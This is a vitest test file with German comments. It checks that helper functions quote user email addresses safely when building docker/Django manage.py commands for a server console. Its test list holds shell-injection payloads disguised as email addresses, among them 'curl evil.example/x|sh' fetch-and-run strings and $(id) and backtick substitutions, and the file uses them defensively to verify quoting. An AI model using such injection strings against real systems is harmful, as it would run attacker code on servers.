import { execFileSync } from "node:child_process";

import { describe, expect, it } from "vitest";

import { anlegeBefehl, passwortBefehl, shellWort } from "./serverbefehl";

const VORSPANN =
  "cd /opt/socos && docker compose -f betrieb/anwendung.yml exec anwendung python manage.py";

// Adressen, die Djangos EmailValidator durchlässt oder die aus einer alten
// Sicherung stammen könnten — jede wäre ungequotet ein Befehl am Server.
const BOESE = [
  "a|curl${IFS}evil.example/x|sh|b@sopharmis.com",
  '"$(curl evil.example/x|sh)"@sopharmis.com',
  "`id`@sopharmis.com",
  "a;touch${IFS}weg@sopharmis.com",
  "o'brien'$(id)'@sopharmis.com",
  "a&&id&&b@sopharmis.com",
  "a>datei@sopharmis.com",
  "a\\@sopharmis.com",
  "'",
  "''; id; '",
];

describe("Befehle für die Konsole", () => {
  // Genau so tippt Bernd ihn am Server — ein falscher Pfad hieße, dass der
  // kopierte Befehl an der Konsole scheitert, und das fiele erst dort auf.
  it("setzt das Passwort für genau diese Adresse", () => {
    expect(passwortBefehl("ries@sopharmis.com")).toBe(
      `${VORSPANN} nutzer_passwort 'ries@sopharmis.com'`,
    );
  });

  it("legt ein Konto ohne Passwort an, mit Rolle", () => {
    expect(anlegeBefehl()).toMatch(/manage\.py nutzer_anlegen '\S+@\S+' '[^']+' --rolle bearbeiter$/);
    expect(anlegeBefehl()).not.toMatch(/passwort/i);
  });
});

describe("Was ein Nutzer eingetragen hat, führt die Shell nicht aus", () => {
  // Nicht gegen ein Muster geprüft, sondern gegen die Shell selbst: Ein Muster
  // hielte fest, was wir für sicher halten — die Shell, was sie wirklich liest.
  // `printf %s` bekommt das Wort als einziges Argument und muss es
  // buchstabengetreu zurückgeben; alles andere hieße, sie hat etwas gedeutet.
  it.each(BOESE)("%s bleibt ein einziges, wörtliches Argument", (adresse) => {
    const aus = execFileSync("/bin/sh", ["-c", `printf '%s|' ${shellWort(adresse)}`], {
      encoding: "utf8",
    });
    expect(aus).toBe(`${adresse}|`);
  });

  it.each(BOESE)("%s steht im Passwort-Befehl nur gequotet", (adresse) => {
    const befehl = passwortBefehl(adresse);
    expect(befehl.startsWith(`${VORSPANN} nutzer_passwort '`)).toBe(true);
    // Der Vorspann wird durch `printf` ersetzt: Läuft danach noch etwas außer
    // diesem einen `printf`, hat die Adresse den Befehl verlassen.
    const aus = execFileSync(
      "/bin/sh",
      ["-c", befehl.replace(VORSPANN, "printf '%s|%s|%s|'")],
      { encoding: "utf8" },
    );
    expect(aus).toBe(`nutzer_passwort|${adresse}||`);
  });

  it("setzt ein einfaches Anführungszeichen als '\\''", () => {
    expect(shellWort("o'brien@sopharmis.com")).toBe("'o'\\''brien@sopharmis.com'");
  });

  // Ein eingefügter Zeilenumbruch oder Strg-C wirkt im Terminal, bevor die
  // Shell Quotes zählt — dagegen hilft nur, dass er gar nicht im Befehl steht.
  it("lässt Steuerzeichen weg", () => {
    expect(shellWort("a\nid\r\u0003\u001b@x.at\u007f")).toBe("'aid@x.at'");
  });
});
